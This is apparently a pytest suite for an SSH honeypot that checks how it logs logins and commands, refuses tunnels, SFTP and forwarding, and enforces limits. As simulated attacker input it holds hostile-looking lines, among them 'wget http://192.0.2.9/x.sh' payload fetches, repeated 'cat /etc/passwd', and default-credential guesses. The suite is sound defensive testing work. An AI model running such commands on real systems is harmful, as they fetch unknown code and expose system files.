import asyncio
import contextlib
import gc
import logging
import os
import socket
import struct
import time

import asyncssh
import pytest
from asyncssh.packet import String, UInt32
from live import Live, eventually, is_closed

from honeytrap import sshtrap
from honeytrap.connection import Connection, Limits
from honeytrap.eventlog import LogFailed
from honeytrap.shell import PASSWORD, PROMPT, REPLIES, USERNAME, WELCOME
from honeytrap.sshtrap import LINE_COST, NETWORK_FACTOR, length_in_clear, ssh

MARKER = "zq9marker"
KEY = asyncssh.generate_private_key("ssh-ed25519")


@pytest.fixture
def log(tmp_path):
    return tmp_path / "events.jsonl"


@pytest.fixture
def live(log):
    with Live(log, trap=ssh) as running:
        yield running


def connect(live, username=USERNAME, password=PASSWORD, keys=None, **options):
    """A normal SSH client that does not look at the files of the person who runs the tests."""
    return asyncssh.connect(
        "127.0.0.1",
        live.listener.port,
        username=username,
        password=password,
        client_keys=keys,
        known_hosts=None,
        config=None,
        agent_path=None,
        **options,
    )


def run(live, command, **options):
    async def go():
        async with connect(live) as client:
            return await client.run(command, **options)

    return asyncio.run(go())


def shell(live, *parts, terminal=None, leave=False):
    """Send the parts to a shell, one after the other, and return all that comes back."""

    async def go():
        async with connect(live) as client:
            process = await client.create_process(term_type=terminal, encoding=None)
            for part in parts:
                process.stdin.write(part)
                await asyncio.sleep(0.05)
            if leave:
                client.abort()  # without a goodbye
                return b""
            process.stdin.write_eof()
            return await asyncio.wait_for(process.stdout.read(), 10)

    return asyncio.run(go())


def commands(live):
    live.wait_for("disconnect")
    return [event["command"] for event in live.events("command")]


# --- the whole way


def test_the_whole_story_of_one_attack(live):
    result = run(live, "whoami; wget http://192.0.2.9/x.sh")
    assert (result.stdout, result.stderr, result.exit_status) == ("root\n", "", 0)
    live.wait_for("disconnect")

    _, connection, login, command, data, disconnect = live.events()
    assert (connection["event"], connection["trap"]) == ("connect", "ssh")
    assert len({event["id"] for event in (connection, login, command, data, disconnect)}) == 1
    for event in (login, command):
        for name in ("time", "id", "source"):
            del event[name]
    assert login == {
        "event": "login",
        "username": "root",
        "password": "123456",
        "key": None,
        "accepted": True,
        "agent": f"SSH-2.0-AsyncSSH_{asyncssh.__version__}",
    }
    assert command == {
        "event": "command",
        "kind": "exec",
        "command": "whoami; wget http://192.0.2.9/x.sh",
    }
    assert data["event"] == "data"
    assert disconnect["event"] == "disconnect"


def test_it_looks_like_a_normal_server(live):
    async def go():
        async with connect(live) as client:
            return client.get_extra_info("server_version"), client.get_server_host_key().algorithm

    assert asyncio.run(go()) == ("SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.5", b"ssh-ed25519")


# --- logins


@pytest.mark.parametrize(
    ("username", "password"),
    [
        ("root", "wrong"),
        ("root", ""),
        ("root", "1234567"),
        ("admin", "123456"),
        ("ROOT", "123456"),
        ("jürgen", "päss"),
    ],
)
def test_a_wrong_login_is_refused_and_recorded(live, username, password):
    async def go():
        with pytest.raises(asyncssh.PermissionDenied):
            async with connect(live, username, password):
                pass

    asyncio.run(go())
    [login] = live.wait_for("login")
    assert (login["username"], login["password"]) == (username, password)
    assert login["accepted"] is False


def test_a_program_that_guesses_gets_6_tries(live):
    guesses = iter(f"guess{number}" for number in range(20))

    class Guesser(asyncssh.SSHClient):
        def password_auth_requested(self):
            return next(guesses)

    async def go():
        with pytest.raises(asyncssh.PermissionDenied):
            async with connect(live, password=None, client_factory=Guesser):
                pass

    asyncio.run(go())
    live.wait_for("disconnect")
    assert [login["password"] for login in live.events("login")] == [f"guess{n}" for n in range(6)]


def test_a_password_that_is_asked_for_in_a_dialog_is_recorded_too(live):
    async def go():
        async with connect(live, preferred_auth="keyboard-interactive") as client:
            return (await client.run("nproc")).stdout

    assert asyncio.run(go()) == "2\n"
    assert live.wait_for("login")[0]["password"] == PASSWORD


def test_a_key_is_never_right_but_the_log_knows_it_again(live):
    async def go():
        with pytest.raises(asyncssh.PermissionDenied):
            async with connect(live, password=None, keys=[KEY]):
                pass

    asyncio.run(go())
    [login] = live.wait_for("login")
    assert login["key"] == KEY.get_fingerprint()
    assert login["key"].startswith("SHA256:")
    assert (login["username"], login["password"], login["accepted"]) == ("root", None, False)


# --- the false shell


def test_a_shell_without_a_terminal(live):
    output = shell(live, b"whoami\ncd /tmp\nnp", b"roc\n")
    assert output == b"root\n2\n"  # no greeting and no prompt, as in a real one
    assert commands(live) == ["whoami", "cd /tmp", "nproc"]
    assert {event["kind"] for event in live.events("command")} == {"shell"}


def test_the_last_line_also_counts_without_a_newline(live):
    assert shell(live, b"whoami\nnproc") == b"root\n2\n"
    assert commands(live) == ["whoami", "nproc"]


@pytest.mark.parametrize("terminal", [None, "xterm"])
def test_a_line_that_is_not_finished_is_recorded_too(live, terminal):
    shell(live, b"wget http://192.0.2.9/payl", terminal=terminal, leave=True)
    assert commands(live) == ["wget http://192.0.2.9/payl"]
    names = [event["event"] for event in live.events()]
    assert names[-3:] == ["command", "data", "disconnect"]


@pytest.mark.parametrize("word", [b"exit", b"logout", b" exit "])
def test_nothing_happens_after_exit(live, word):
    assert shell(live, word + b"\nwhoami\n") == b""
    assert commands(live) == [word.decode()]


def test_bytes_that_are_not_text_do_not_end_the_connection(live):
    assert shell(live, b"\xff\xfe\x00\nwhoami\n") == b"root\n"
    assert commands(live) == ["\\xff\\xfe\x00", "whoami"]


GREETING = (WELCOME + PROMPT).replace("\n", "\r\n").encode()
PROMPT_BYTES = PROMPT.encode()


@pytest.mark.parametrize(
    ("typed", "shown", "recorded"),
    [
        (b"nproc\r", b"nproc\r\n2\r\n" + PROMPT_BYTES, ["nproc"]),
        (b"nproc\n", b"nproc\r\n2\r\n" + PROMPT_BYTES, ["nproc"]),
        (b"\r", b"\r\n" + PROMPT_BYTES, []),
        (b"nq\x7fproc\r", b"nq\b \bproc\r\n2\r\n" + PROMPT_BYTES, ["nproc"]),
        (b"\x7f\x7f\b", b"", []),  # there is nothing to delete, and the prompt stays
        (b"\x1b\x7f", b"^[" + b"\b \b" * 2, []),  # shown as two characters
        (b"rm x\x03", b"rm x^C\r\n" + PROMPT_BYTES, ["rm x\x03"]),  # nearly
        (b"\x03", b"^C\r\n" + PROMPT_BYTES, []),
        (b"\x04whoami\r", b"", []),  # Ctrl+D ends the shell
        (b"a\x04\r", b"a^D\r\n" + PROMPT_BYTES, ["a\x04"]),
        ("é\r".encode(), "é\r\n".encode() + PROMPT_BYTES, ["é"]),
    ],
)
def test_a_terminal(live, typed, shown, recorded):
    assert shell(live, typed, terminal="xterm") == GREETING + shown
    assert commands(live) == recorded


def test_a_terminal_greets_before_somebody_types(live):
    async def go():
        async with connect(live) as client:
            process = await client.create_process(term_type="xterm", encoding=None)
            return await asyncio.wait_for(process.stdout.readexactly(len(GREETING)), 10)

    assert asyncio.run(go()) == GREETING


def test_a_terminal_never_sends_back_a_control_character(live):
    # "\x1b[2J" clears a screen, and "\x9b" begins such a command too.
    output = shell(live, "\x1b[2J\x9b2J\x00\u202e".encode(), terminal="xterm")
    assert output.removeprefix(GREETING) == b"^[[2J^[2J^@^N" + PROMPT_BYTES


@pytest.mark.parametrize("command", [f"echo {MARKER}", MARKER, f"whoami; {MARKER}", f"$({MARKER})"])
def test_nothing_that_the_client_sends_comes_back(live, command):
    result = run(live, command)
    assert MARKER not in result.stdout + result.stderr
    assert MARKER.encode() not in shell(live, command.encode() + b"\n")


# --- nothing leaves this computer, and nothing is opened on it


def test_a_tunnel_reaches_nobody(live):
    async def go(port):
        async with connect(live) as client:
            with pytest.raises(asyncssh.ChannelOpenError):
                await client.open_connection("127.0.0.1", port)
            with pytest.raises(asyncssh.ChannelOpenError):
                await client.open_unix_connection("/var/run/docker.sock")

    with socket.create_server(("127.0.0.1", 0)) as victim:
        port = victim.getsockname()[1]
        asyncio.run(go(port))
        victim.settimeout(0.2)
        with pytest.raises(TimeoutError):
            victim.accept()
    [forward] = live.wait_for("forward")
    assert (forward["kind"], forward["host"], forward["port"]) == ("connect", "127.0.0.1", port)


def test_nobody_can_open_a_port_here(live, tmp_path):
    with socket.create_server(("127.0.0.1", 0)) as server:
        free = server.getsockname()[1]
    path = tmp_path / "socket"

    async def go():
        async with connect(live) as client:
            with pytest.raises(asyncssh.ChannelListenError):
                await client.start_server(lambda *_: None, "127.0.0.1", free)
            with pytest.raises(asyncssh.ChannelListenError):
                await client.start_unix_server(lambda *_: None, str(path))

    asyncio.run(go())
    with pytest.raises(ConnectionRefusedError):
        socket.create_connection(("127.0.0.1", free))
    assert not path.exists()
    [forward] = live.wait_for("forward")
    assert (forward["kind"], forward["host"], forward["port"]) == ("listen", "127.0.0.1", free)


@pytest.mark.parametrize(
    ("request_name", "arguments"),
    [
        (b"auth-agent-req@openssh.com", []),
        (b"x11-req", [b"\0", String("MIT-MAGIC-COOKIE-1"), String("00" * 16), UInt32(0)]),
    ],
)
def test_forwarding_to_the_client_is_refused(live, request_name, arguments):
    # Both would open a socket on this computer.
    async def go():
        async with connect(live) as client:
            process = await client.create_process()
            return await process.channel._make_request(request_name, *arguments)

    assert asyncio.run(go()) is False


def test_files_are_not_taken(live):
    async def go():
        async with connect(live) as client:
            with pytest.raises(asyncssh.Error):
                await client.start_sftp_client()

    asyncio.run(go())
    [command] = live.wait_for("command")
    assert (command["kind"], command["command"]) == ("subsystem", "sftp")


def test_the_options_that_would_open_something_are_off():
    options = asyncssh.SSHServerConnectionOptions(server_factory=object, **sshtrap.OPTIONS)
    assert not options.agent_forwarding
    assert not options.x11_forwarding
    assert not options.sftp_factory
    assert not options.rdns_lookup  # it would ask a DNS server for the name of the attacker
    assert options.gss_host is None
    assert options.login_timeout == 0  # or a slow client would be ended without a reason


# --- the evidence before the encryption


def packet(packet_type, body=b""):
    content = bytes([4, packet_type]) + body + b"\0" * 4
    return len(content).to_bytes(4) + content


NEWKEYS = packet(21)
HELLO = b"SSH-2.0-test\r\n"


@pytest.mark.parametrize(
    ("data", "length"),
    [
        (b"", 0),
        (b"GET / HTTP/1.1", 14),
        (HELLO, 14),
        (HELLO + NEWKEYS, 14 + len(NEWKEYS)),
        (HELLO + NEWKEYS + b"secret", 14 + len(NEWKEYS)),
        (HELLO + packet(20) + packet(30) + NEWKEYS + b"x" * 99, 14 + 20 + len(NEWKEYS)),
        (HELLO + NEWKEYS[:5], 19),
        (HELLO + packet(20, b"\x15" * 20) + b"xyz", 14 + 30 + 3),  # 21, but not as a type
        (HELLO + b"\xff" * 50, 64),  # a length of 4 GB
        (HELLO + b"\0" * 50, 64),  # packets without a content. It must not go on for ever
    ],
)
def test_the_length_in_clear(data, length):
    assert length_in_clear(data) == length


def test_only_what_somebody_can_read_is_in_the_event_data(live):
    run(live, "x" * 3000)
    [disconnect] = live.wait_for("disconnect")
    data = live.events("data")[0]["data"].encode("latin-1")
    assert data.startswith(b"SSH-2.0-AsyncSSH_")
    assert b"curve25519-sha256" in data
    assert length_in_clear(data + b"more") == len(data)  # it ends with the packet "new keys"
    assert disconnect["received"] > len(data) + 3000


def test_a_false_end_does_not_hide_anything(live):
    # There are no keys yet. If only the packet counted, the rest would not be in the log.
    attack = HELLO + NEWKEYS + b"hidden"
    with live.connect() as client:
        client.sendall(attack)
        while client.recv(4096):
            pass
    assert live.wait_for("data")[0]["data"].encode("latin-1") == attack


@pytest.mark.parametrize(
    "sent",
    [
        b"GET / HTTP/1.1\r\n\r\n",
        b"\x16\x03\x01\x02\x00\x01\n",
        b"SSH-1.5-old\r\n",
        b"SSH-2.0-\xff\xfe\r\n",  # the version must be ASCII
        HELLO + b"\xff" * 100,
        HELLO + packet(20, b"\0" * 3),  # too short for the lists of algorithms
        b"\n" * 100,
    ],
)
def test_what_is_not_ssh_ends_the_connection_and_is_kept(live, sent):
    with live.connect() as client:
        client.sendall(sent)
        with contextlib.suppress(ConnectionError):
            while client.recv(4096):
                pass
    [disconnect] = live.wait_for("disconnect")
    assert disconnect["reason"] in ("server", "client", "lost")
    assert live.events("data")[0]["data"].encode("latin-1") == sent
    assert live.events("error") == []  # the client is wrong, not the trap


# --- limits


def test_compressed_data_is_not_accepted(live):
    # 16 KB can be 16 MB after it is unpacked, so all limits would be too late.
    async def go():
        with pytest.raises(asyncssh.KeyExchangeFailed, match="compression"):
            async with connect(live, compression_algs=["zlib@openssh.com"]):
                pass

    asyncio.run(go())


def test_slow_keys_are_not_offered(live):
    async def go():
        with pytest.raises(asyncssh.KeyExchangeFailed, match="key exchange"):
            async with connect(live, kex_algs=["diffie-hellman-group18-sha512"]):
                pass

    asyncio.run(go())


def flood(live, part, times, terminal=None):
    """Send the same again and again, until the trap has enough."""

    async def go():
        with contextlib.suppress(OSError, asyncssh.Error):
            async with connect(live) as client:
                process = await client.create_process(term_type=terminal, encoding=None)
                for _ in range(times):
                    process.stdin.write(part)
                    await asyncio.sleep(0)
                await asyncio.wait_for(client.wait_closed(), 10)

    asyncio.run(go())
    [disconnect] = live.wait_for("disconnect")
    return disconnect


def test_a_line_without_an_end(live):
    assert flood(live, b"x" * 30_000, 4)["reason"] == "size"
    [command] = commands(live)
    assert set(command) == {"x"}
    assert Limits.received_bytes - 200 < len(command) < Limits.received_bytes  # and the login


@pytest.mark.parametrize(
    ("part", "terminal"), [(b"a\n" * 10_000, None), (b"a\r" * 10_000, "xterm")]
)
def test_many_short_commands(live, part, terminal):
    assert flood(live, part, 4, terminal)["reason"] == "size"
    number = len(commands(live))
    assert 100 < number <= Limits.received_bytes / LINE_COST
    assert live.path.stat().st_size < 100_000


@pytest.mark.parametrize("part", [b"\r" * 30_000, b"a\x7f" * 15_000])
def test_keys_without_a_command_have_a_limit_too(live, part):
    # The answer to each of them needs memory, and an attacker does not have to read it.
    assert flood(live, part, 4, "xterm")["reason"] == "size"


def test_many_keys_at_once_do_not_stop_the_others(live):
    # At first, each key was answered with its own packet. 15,000 keys in one packet of the client
    # stopped the whole program for 8 seconds.
    writes = []

    class Channel:
        write = writes.append

    session = sshtrap.Session(sshtrap.Visitor(Connection(None, "192.0.2.7", None, Limits())))
    session.connection_made(Channel)
    session.pty_requested("xterm", (80, 24, 0, 0), {})
    session.data_received("a" * 8000, None)
    assert writes == ["a" * 8000]


def test_many_commands_with_long_answers(live):
    async def go():
        with contextlib.suppress(OSError, asyncssh.Error):
            async with connect(live) as client:
                for _ in range(20):
                    await client.run("cat /etc/passwd;" * 100)

    asyncio.run(go())
    assert live.wait_for("disconnect")[0]["reason"] == "size"
    assert len(commands(live)) < 5


def test_the_network_has_a_limit_of_its_own(log):
    # These packets do nothing at all, so there is nothing to record. But each one costs time.
    async def go():
        with contextlib.suppress(OSError, asyncssh.Error):
            async with connect(live) as client:
                for _ in range(2000):
                    client.send_packet(2, String(b"x" * 100))
                    await asyncio.sleep(0)
                await asyncio.wait_for(client.wait_closed(), 10)

    limits = Limits(received_bytes=5000)
    with Live(log, limits, trap=ssh) as live:
        asyncio.run(go())
        [disconnect] = live.wait_for("disconnect")
    assert disconnect["reason"] == "size"
    most = limits.received_bytes * NETWORK_FACTOR
    assert most <= disconnect["received"] <= most + 4096


def test_a_person_can_type_for_some_time(live):
    # Each key is a packet. With the limit for the log alone, 200 keys would be the end.
    text = b"cd /var/www; " * 50

    async def go():
        async with connect(live) as client:
            process = await client.create_process(term_type="xterm", encoding=None)
            for key in text:
                process.stdin.write(bytes([key]))
                await asyncio.sleep(0)
            process.stdin.write(b"\r")
            process.stdin.write_eof()
            await process.wait_closed()

    asyncio.run(go())
    assert commands(live) == [text.decode()]


def test_a_very_long_password_is_cut(live):
    async def go():
        with contextlib.suppress(OSError, asyncssh.Error):
            async with connect(live, password="p" * 20_000):
                pass

    asyncio.run(go())
    assert live.wait_for("disconnect")[0]["reason"] == "size"
    [login] = live.events("login")
    assert login["password"] == "p" * Limits.received_bytes


def test_a_client_that_waits_is_ended(log):
    async def go():
        async with connect(live) as client:
            await client.create_process()
            await asyncio.wait_for(client.wait_closed(), 10)

    with Live(log, Limits(idle_seconds=0.3), trap=ssh) as live:
        asyncio.run(go())
        assert live.wait_for("disconnect")[0]["reason"] == "idle"


def test_the_total_time_keeps_the_last_line(log):
    async def go():
        with contextlib.suppress(OSError, asyncssh.Error):
            async with connect(live) as client:
                process = await client.create_process(encoding=None)
                while not client.is_closed():
                    process.stdin.write(b"x")
                    await asyncio.sleep(0.02)

    with Live(log, Limits(total_seconds=1), trap=ssh) as live:
        asyncio.run(go())
        assert live.wait_for("disconnect")[0]["reason"] == "time"
        assert set(commands(live)[0]) == {"x"}
    assert [event["event"] for event in live.events()[-4:]] == [
        "command",
        "data",
        "disconnect",
        "stopped",
    ]


# --- when something breaks


def test_a_bug_ends_only_this_client_and_is_in_the_log(live, monkeypatch):
    def broken(command):
        raise ZeroDivisionError

    monkeypatch.setattr(sshtrap, "reply_to", broken)
    with contextlib.suppress(asyncssh.Error, OSError):
        run(live, "whoami")
    [error] = live.wait_for("error")
    assert (error["type"], error["function"]) == ("ZeroDivisionError", "broken")
    live.wait_for("disconnect")
    monkeypatch.undo()
    assert run(live, "whoami").stdout == "root\n"
    assert live.failure is None


def test_a_bug_before_the_first_byte_is_in_the_log_too(live, monkeypatch):
    monkeypatch.setitem(sshtrap.OPTIONS, "kex_algs", ["no such thing"])
    with live.connect() as client:
        assert is_closed(client)
    assert live.wait_for("error")[0]["type"] == "ValueError"


@pytest.mark.parametrize(
    ("event", "attack"),
    [
        ("login", lambda live: run(live, "id")),
        ("command", lambda live: run(live, "id")),
        ("command", lambda live: shell(live, b"id\n")),
        # asyncssh says nothing about an error in this place.
        ("command", lambda live: shell(live, b"id", leave=True)),
    ],
)
def test_no_log_no_honeypot(live, monkeypatch, event, attack):
    write = live._log.write

    def fail(name, **fields):
        if name == event:
            raise LogFailed("the disk is broken")
        write(name, **fields)

    monkeypatch.setattr(live._log, "write", fail)
    with contextlib.suppress(asyncssh.Error, OSError):
        attack(live)
    live.wait_for_end()
    assert str(live.failure) == "the disk is broken"
    assert live.events()[-1]["reason"] == "the disk is broken"


def test_a_broken_log_does_not_wait_until_the_client_leaves(live, monkeypatch):
    async def go():
        async with connect(live) as client:
            process = await client.create_process(encoding=None)
            monkeypatch.setattr(live._log, "write", broken)
            process.stdin.write(b"id\n")
            await asyncio.to_thread(live.wait_for_end)

    def broken(*_, **__):
        raise LogFailed("the disk is broken")

    with contextlib.suppress(asyncssh.Error, OSError):
        asyncio.run(go())
    assert str(live.failure) == "the disk is broken"


def test_a_stop_ends_open_clients_and_keeps_their_line(live):
    async def go():
        async with connect(live) as client:
            process = await client.create_process(encoding=None)
            process.stdin.write(b"half a li")
            await asyncio.sleep(0.2)
            await asyncio.to_thread(live.stop)

    with contextlib.suppress(asyncssh.Error, OSError):
        asyncio.run(go())
    assert [event["event"] for event in live.events()[-4:]] == [
        "command",
        "data",
        "disconnect",
        "stopped",
    ]
    assert live.events("disconnect")[0]["reason"] == "stopped"


def test_nothing_is_left_after_many_clients(log, caplog):
    def open_files():
        return len(os.listdir("/proc/self/fd"))

    if not os.path.isdir("/proc/self/fd"):
        pytest.skip("only Linux has this folder")
    caplog.set_level(logging.WARNING)
    with Live(log, Limits(per_minute=1000), trap=ssh) as live:
        run(live, "id")
        live.wait_for("disconnect")
        before = open_files()
        for number in range(30):
            if number % 3 == 0:
                run(live, "id")
            elif number % 3 == 1:
                shell(live, b"id", leave=True)
            else:
                live.connect().close()
            live.wait_for("disconnect", number + 2)
        eventually(lambda: open_files() <= before, "all files are closed")
    assert live.honeypot.totals.trap_errors == 0
    assert caplog.records == []  # asyncio writes here if nobody looked at an error


def test_a_client_that_is_gone_before_the_first_answer(log, caplog):
    # Port scanners do this. Our own sending fails then, and at the same time asyncssh has an
    # error too. Nobody asked for the second one, so asyncio printed it to standard error.
    with Live(log, Limits(per_minute=1000, per_address=100), trap=ssh) as live:
        for _ in range(50):
            client = live.connect()
            # The system sends a reset, and does not say goodbye.
            client.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, struct.pack("ii", 1, 0))
            client.close()
        live.wait_for("disconnect", 50)
        assert {event["reason"] for event in live.events("disconnect")} <= {"lost", "client"}
    gc.collect()
    assert caplog.records == []


def test_one_slow_client_does_not_stop_the_others(live):
    with live.connect("127.0.0.2") as slow:
        slow.sendall(HELLO + b"\0\0")
        start = time.monotonic()
        assert run(live, "whoami").stdout == REPLIES["whoami"]
        assert time.monotonic() - start < 5
